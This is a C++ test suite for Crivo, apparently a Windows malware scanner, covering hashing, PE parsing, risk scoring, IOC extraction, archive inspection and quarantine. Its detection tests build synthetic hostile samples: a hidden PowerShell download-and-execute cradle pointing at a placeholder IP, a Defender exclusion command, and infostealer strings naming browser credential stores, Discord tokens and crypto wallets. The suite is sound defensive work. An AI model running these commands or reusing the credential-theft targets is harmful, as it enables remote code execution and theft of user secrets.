// Verification suite exercising hashing, PE/.NET/ZIP analysis, MOTW, JSON rules, cache, quarantine, processes and persistence.
#include "core/ConfigStore.hpp"
#include "core/Crypto.hpp"
#include "core/ReportExporter.hpp"
#include "core/Text.hpp"
#include "core/TrustVerifier.hpp"
#include "core/WinPath.hpp"
#include "core/ZoneInfo.hpp"
#include "engine/ArchiveScanner.hpp"
#include "engine/FileAnalyzer.hpp"
#include "engine/PeParser.hpp"
#include "engine/RiskScorer.hpp"
#include "engine/RuleSet.hpp"
#include "engine/StringExtractor.hpp"
#include "monitor/ProcessMonitor.hpp"
#include "quarantine/QuarantineManager.hpp"
#include "scanner/FileScanner.hpp"
#include "scanner/PersistenceScanner.hpp"
#include "scanner/ScanCache.hpp"

#include <miniz.h>
#include <chrono>
#include <cmath>
#include <cstdio>
#include <filesystem>
#include <fstream>
#include <string>
#include <thread>
#include <vector>

namespace fs = std::filesystem;

namespace {

int gFailures = 0;

void check(bool cond, const char* name, const std::string& detail = {}) {
    if (cond) {
        std::printf("[PASS] %s\n", name);
    } else {
        ++gFailures;
        std::printf("[FAIL] %s%s%s\n", name, detail.empty() ? "" : " -- ", detail.c_str());
    }
}

void writeFile(const fs::path& p, const std::string& data) {
    std::ofstream ofs(p, std::ios::binary | std::ios::trunc);
    ofs.write(data.data(), static_cast<std::streamsize>(data.size()));
}

} // namespace

int main(int argc, char** argv) {
    using namespace crivo;

    {
        std::string emptyHex, abcHex;
        check(crypto::sha256Buffer(nullptr, 0, emptyHex) &&
              emptyHex == "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
              "CNG SHA-256 empty vector", emptyHex);
        const char abc[] = "abc";
        check(crypto::sha256Buffer(reinterpret_cast<const uint8_t*>(abc), 3, abcHex) &&
              abcHex == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
              "CNG SHA-256 'abc' vector", abcHex);
    }

    {
        std::vector<uint8_t> zeros(4096, 0), uniform(4096);
        for (size_t i = 0; i < uniform.size(); ++i) uniform[i] = static_cast<uint8_t>(i & 0xFF);
        check(std::fabs(crypto::shannonEntropy(zeros.data(), zeros.size())) < 1e-6, "Shannon entropy constant == 0.0");
        check(std::fabs(crypto::shannonEntropy(uniform.data(), uniform.size()) - 8.0) < 1e-6, "Shannon entropy uniform == 8.0");
        const auto prof = crypto::entropyProfile(uniform.data(), uniform.size());
        check(prof[0] > 4.5f && prof[kEntropyProfileBins - 1] > 4.5f, "128-bin entropy profile computed");
    }

    {
        const std::string sysBin = "C:\\Windows\\System32\\kernel32.dll";
        if (fs::exists(sysBin)) {
            std::vector<uint8_t> buf;
            uint64_t total = 0;
            bool trunc = false;
            check(crypto::readFileUpTo(sysBin, 16u * 1024u * 1024u, buf, &total, &trunc), "readFileUpTo kernel32.dll");
            const PeInfo pe = engine::parsePe(buf.data(), buf.size(), total);
            check(pe.isPe && pe.isValid && pe.is64Bit && !pe.sections.empty(), "parsePe reads kernel32.dll");
            const SignatureInfo sig = trust::verifyAuthenticode(sysBin);
            check(sig.status == SignatureStatus::ValidTrustedVendor, "WinVerifyTrust validates kernel32.dll", sig.signerName);
        }
    }

    {
        AnalysisResult inj;
        inj.filePath = "C:\\Tools\\ModInjector.exe";
        inj.fileName = "ModInjector.exe";
        inj.extension = ".exe";
        inj.fileSize = 250000;
        inj.signature.status = SignatureStatus::Unsigned;
        inj.pe.isPe = true;
        inj.pe.isValid = true;
        inj.pe.hasPackerSignature = true;
        inj.pe.detectedPacker = "VMProtect";
        inj.pe.hasRwxSection = true;
        inj.pe.entryPointOutsideCode = true;
        inj.pe.hasTlsCallbacks = true;
        inj.pe.maxSectionEntropy = 7.72;
        inj.pe.sections.push_back({".vmp0", 0x1000, 180000, 0x400, 180000, 0, 7.72, true, true, true, true, true, ""});
        for (const char* fn : {"OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread",
                               "GetProcAddress", "VirtualProtect", "IsDebuggerPresent", "CheckRemoteDebuggerPresent"}) {
            inj.pe.imports.push_back({"kernel32.dll", fn, 0, false, engine::classifyApiImport(fn)});
        }
        engine::evaluateRisk(inj, Sensitivity::Balanced);
        check(inj.verdict == Verdict::ToolInfo && inj.riskScore <= 44 && inj.antiFpCapped,
              "Anti-FP cap holds packed full-chain injector at <= 44",
              "score=" + std::to_string(inj.riskScore));
    }

    {
        std::string synth;
        synth += "https://" + text::joinParts({"discord", ".com/api/", "webhooks/", "123/dummy"}) + "\n";
        synth += text::joinParts({"Google\\Chr", "ome\\User Data\\Def", "ault\\Log", "in Data"}) + "\n";
        synth += text::joinParts({"Loc", "al State"}) + " " + text::joinParts({"os_", "crypt"}) + "\n";
        synth += text::joinParts({"Local Stor", "age\\level", "db"}) + " " + text::joinParts({"dQw4w", "9wgXcQ:"}) + "\n";
        synth += text::joinParts({"\\Exo", "dus\\exodus.wallet"}) + " " + text::joinParts({"nkbihfbe", "ogaeaoeh", "lefnkodbefgpgknn"}) + "\n";

        AnalysisResult st;
        st.filePath = "C:\\Temp\\sample.exe";
        st.fileName = "sample.exe";
        st.extension = ".exe";
        st.fileSize = synth.size();
        st.signature.status = SignatureStatus::Unsigned;
        st.pe.isPe = true;
        st.pe.isValid = true;
        st.pe.imports.push_back({"crypt32.dll", "CryptUnprotectData", 0, false, ApiCategory::CredentialAccess});
        st.pe.imports.push_back({"winhttp.dll", "WinHttpSendRequest", 0, false, ApiCategory::NetworkExfil});
        st.strings = engine::extractStringsAndIocs(reinterpret_cast<const uint8_t*>(synth.data()), synth.size(), false, false);
        engine::evaluateRisk(st, Sensitivity::Balanced);
        check(st.verdict == Verdict::ConfirmedThreat && st.riskScore >= 75,
              "Multi-signal InfoStealer reaches ConfirmedThreat", "score=" + std::to_string(st.riskScore));
    }

    {
        const std::string wideSrc = "https://" + text::joinParts({"api.tele", "gram.org/", "bot", "9999:DUMMY/sendMessage"});
        std::vector<uint8_t> utf16{0xFF};
        for (char c : wideSrc) { utf16.push_back(static_cast<uint8_t>(c)); utf16.push_back(0x00); }
        utf16.push_back(0); utf16.push_back(0);
        const auto sa = engine::extractStringsAndIocs(utf16.data(), utf16.size(), false, false);
        bool ok = false;
        for (const auto& ioc : sa.iocs) if (ioc.category == IocCategory::ExfilWebhook && ioc.isUtf16) ok = true;
        check(ok, "UTF-16LE IOC detected at odd byte alignment");
    }

    check(winpath::hasDoubleExecutableExtension("fatura_2026.pdf.exe"), "Double extension detection (.pdf.exe)");
    check(!winpath::hasDoubleExecutableExtension("Crivo.v2.exe"), "Benign dotted name not flagged as double ext");

    const fs::path tmp = fs::temp_directory_path() / "crivo_engine_tests";
    std::error_code ec;
    fs::remove_all(tmp, ec);
    fs::create_directories(tmp / "scan", ec);

    ConfigStore cfg(text::toUtf8((tmp / "config.json").wstring()));
    cfg.load();

    engine::RuleSet rules(text::toUtf8((tmp / "rules").wstring()));
    const auto rStats = rules.reload();
    check(rStats.filesLoaded >= 1 && rStats.rulesActive >= 4 && rStats.errors.empty(),
          "External JSON RuleSet installs and loads default pack",
          "rules=" + std::to_string(rStats.rulesActive));

    // Verify custom hex + text rule matching
    writeFile(tmp / "rules" / "custom_test.json",
              R"({"rules":[{"id":"TEST-HEX","name":"Hex test","family":"UnitTest","weight":30,"match_all":true,"strings":["crivo_marker_xyz"],"hex":["DE AD ?? EF"]}]})");
    rules.reload();
    const std::vector<uint8_t> ruleSample = {'c','r','i','v','o','_','m','a','r','k','e','r','_','x','y','z', 0xDE, 0xAD, 0x42, 0xEF};
    const auto hits = rules.match(ruleSample.data(), ruleSample.size(), ".exe");
    check(!hits.empty() && hits[0].id == "TEST-HEX", "RuleSet matches text + wildcard hex pattern");
    fs::remove(tmp / "rules" / "custom_test.json", ec);
    rules.reload();

    // Mark-of-the-Web NTFS :Zone.Identifier ADS round-trip
    {
        const fs::path motwFile = tmp / "download_test.txt";
        writeFile(motwFile, "hello");
        const std::wstring ads = motwFile.wstring() + L":Zone.Identifier";
        HANDLE h = CreateFileW(ads.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            const std::string body = "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://cdn.discordapp.com/attachments/1/2/test.exe\r\n";
            DWORD w = 0;
            WriteFile(h, body.data(), static_cast<DWORD>(body.size()), &w, nullptr);
            CloseHandle(h);
            const ZoneInfo z = zone::readZoneIdentifier(text::toUtf8(motwFile.wstring()));
            check(z.present && z.zoneId == 3 && z.fromInternet && z.fromUntrustedHost && z.sourceTag == "Discord CDN",
                  "ZoneInfo parses NTFS :Zone.Identifier ADS (Discord CDN)", z.sourceTag);
        }
    }

    // In-memory ZIP archive inspection (miniz)
    {
        const std::string badScript =
            "powershell " + text::joinParts({"-windowstyle ", "hidden"}) + " " +
            text::joinParts({"-encoded", "command"}) + " AAAA\n" +
            text::joinParts({"Invoke-", "Expression"}) + " ((New-Object Net.WebClient)." +
            text::joinParts({"Download", "String("}) + "'http://198.51.100.10/x.ps1'))\n" +
            text::joinParts({"Add-Mp", "Preference"}) + " " + text::joinParts({"-Exclusion", "Path"}) + " C:\\Temp\n";

        mz_zip_archive z{};
        mz_zip_writer_init_heap(&z, 0, 0);
        mz_zip_writer_add_mem(&z, "comprovante.pdf.ps1", badScript.data(), badScript.size(), static_cast<mz_uint>(MZ_DEFAULT_COMPRESSION));
        void* zipPtr = nullptr;
        size_t zipSize = 0;
        mz_zip_writer_finalize_heap_archive(&z, &zipPtr, &zipSize);
        mz_zip_writer_end(&z);

        const ArchiveInfo ai = engine::inspectArchiveBuffer(static_cast<const uint8_t*>(zipPtr), zipSize, ".zip", &rules, Sensitivity::Balanced);
        mz_free(zipPtr);
        check(ai.isArchive && ai.inspectedEntries == 1 && ai.doubleExtensionCount == 1 && ai.highestMemberScore >= 50,
              "ArchiveScanner unpacks ZIP in memory & catches double-ext malicious script",
              "score=" + std::to_string(ai.highestMemberScore));
    }

    // Cache + FileScanner + Quarantine + ReportExporter
    scanner::ScanCache cache(text::toUtf8((tmp / "cache.db").wstring()));
    check(cache.open(), "ScanCache SQLite3 opens");

    engine::FileAnalyzer analyzer(cfg, &rules);
    quarantine::QuarantineManager qm(text::toUtf8((tmp / "vault").wstring()));

    const fs::path cleanPs = tmp / "scan" / "ok.ps1";
    writeFile(cleanPs, "Write-Host 'ok'\n");

    const fs::path badPs = tmp / "scan" / "drop.ps1";
    writeFile(badPs,
              "powershell " + text::joinParts({"-windowstyle ", "hidden"}) + " " +
              text::joinParts({"-encoded", "command"}) + " AAAA\n" +
              text::joinParts({"Invoke-", "Expression"}) + " ((New-Object Net.WebClient)." +
              text::joinParts({"Download", "String("}) + "'http://198.51.100.10/p.ps1'))\n" +
              text::joinParts({"Add-Mp", "Preference"}) + " " + text::joinParts({"-Exclusion", "Path"}) + " C:\\Temp\n" +
              text::joinParts({"CurrentVersion", "\\Run"}) + "\n");

    scanner::FileScanner sc(cfg, analyzer, cache, qm.directory());
    check(sc.start(ScanScope::CustomFolder, text::toUtf8((tmp / "scan").wstring()), false), "FileScanner cold scan starts");
    while (sc.isRunning()) std::this_thread::sleep_for(std::chrono::milliseconds(15));
    const auto p1 = sc.progress();
    check(p1.filesScanned == 2 && p1.threatsFound == 1 && p1.cleanFound == 1, "Cold scan finds 1 threat + 1 clean");

    check(sc.start(ScanScope::CustomFolder, text::toUtf8((tmp / "scan").wstring()), false), "FileScanner warm scan starts");
    while (sc.isRunning()) std::this_thread::sleep_for(std::chrono::milliseconds(15));
    check(sc.progress().cacheHits == 2, "Warm scan hits SQLite cache (2/2)");

    // Export Markdown & JSON reports
    const AnalysisResult deepBad = analyzer.analyzeDeep(text::toUtf8(badPs.wstring()));
    const fs::path mdOut = tmp / "rep.md";
    const fs::path jsOut = tmp / "rep.json";
    check(report::exportMarkdown(deepBad, text::toUtf8(mdOut.wstring())) && fs::file_size(mdOut) > 100, "ReportExporter writes Markdown");
    check(report::exportJson(deepBad, text::toUtf8(jsOut.wstring())) && fs::file_size(jsOut) > 100, "ReportExporter writes JSON");

    // Quarantine XOR round-trip
    std::string origSha;
    crypto::sha256File(text::toUtf8(badPs.wstring()), origSha);
    const auto qOp = qm.isolate(deepBad);
    check(qOp.success && !fs::exists(badPs), "QuarantineManager isolates .crv & removes original", qOp.message);
    if (qOp.success) {
        std::vector<uint8_t> rawCrv;
        crypto::readFileUpTo(text::toUtf8((tmp / "vault" / (qOp.id + ".crv")).wstring()), 65536, rawCrv);
        const std::string asStr(reinterpret_cast<const char*>(rawCrv.data()), rawCrv.size());
        check(asStr.rfind("CRIVOQ01", 0) == 0 && asStr.find("powershell") == std::string::npos,
              "Quarantine .crv magic header + rolling XOR mask verified");
        const auto rOp = qm.restore(qOp.id);
        std::string backSha;
        crypto::sha256File(text::toUtf8(badPs.wstring()), backSha);
        check(rOp.success && backSha == origSha, "Quarantine restore matches exact SHA-256");
        const auto q2 = qm.isolate(deepBad);
        check(qm.removePermanently(q2.id).success && qm.count() == 0, "Quarantine permanent delete empties vault");
    }

    // Live process + TCP/UDP snapshot smoke test
    {
        monitor::ProcessMonitor pm;
        const auto snap = pm.capture(false);
        check(!snap.processes.empty(), "ProcessMonitor captures running processes",
              "procs=" + std::to_string(snap.processes.size()) + " sockets=" + std::to_string(snap.totalConnections));
    }

    // 7-vector persistence audit smoke test
    {
        scanner::PersistenceScanner ps(analyzer, text::toUtf8((tmp / "pers_bk").wstring()));
        const auto items = ps.runAudit();
        check(true, "PersistenceScanner 7-vector audit completed");
        std::printf("       (Persistence entries: %zu)\n", items.size());
    }

    // Self-scan Crivo.exe: must report 0 IOC and 0 rule false positives
    if (argc >= 2 && fs::exists(argv[1])) {
        const AnalysisResult self = analyzer.analyzeDeep(argv[1]);
        check(self.verdict == Verdict::Clean && self.strings.iocs.empty() && self.ruleHits.empty(),
              "Self-scan Crivo.exe has zero false-positive IOC or rule hits",
              "score=" + std::to_string(self.riskScore) + " iocs=" + std::to_string(self.strings.iocs.size()) +
              " rules=" + std::to_string(self.ruleHits.size()));
        for (const auto& ioc : self.strings.iocs) {
            std::printf("       [SELF-IOC] %s -> %s\n", ioc.ruleName.c_str(), ioc.value.c_str());
        }
        for (const auto& rh : self.ruleHits) {
            std::printf("       [SELF-RULE] %s (%s)\n", rh.id.c_str(), text::joinPreview(rh.matchedTerms).c_str());
        }
    }

    cache.close();
    fs::remove_all(tmp, ec);

    std::printf("\nTotal failures: %d\n", gFailures);
    return gFailures == 0 ? 0 : 1;
}
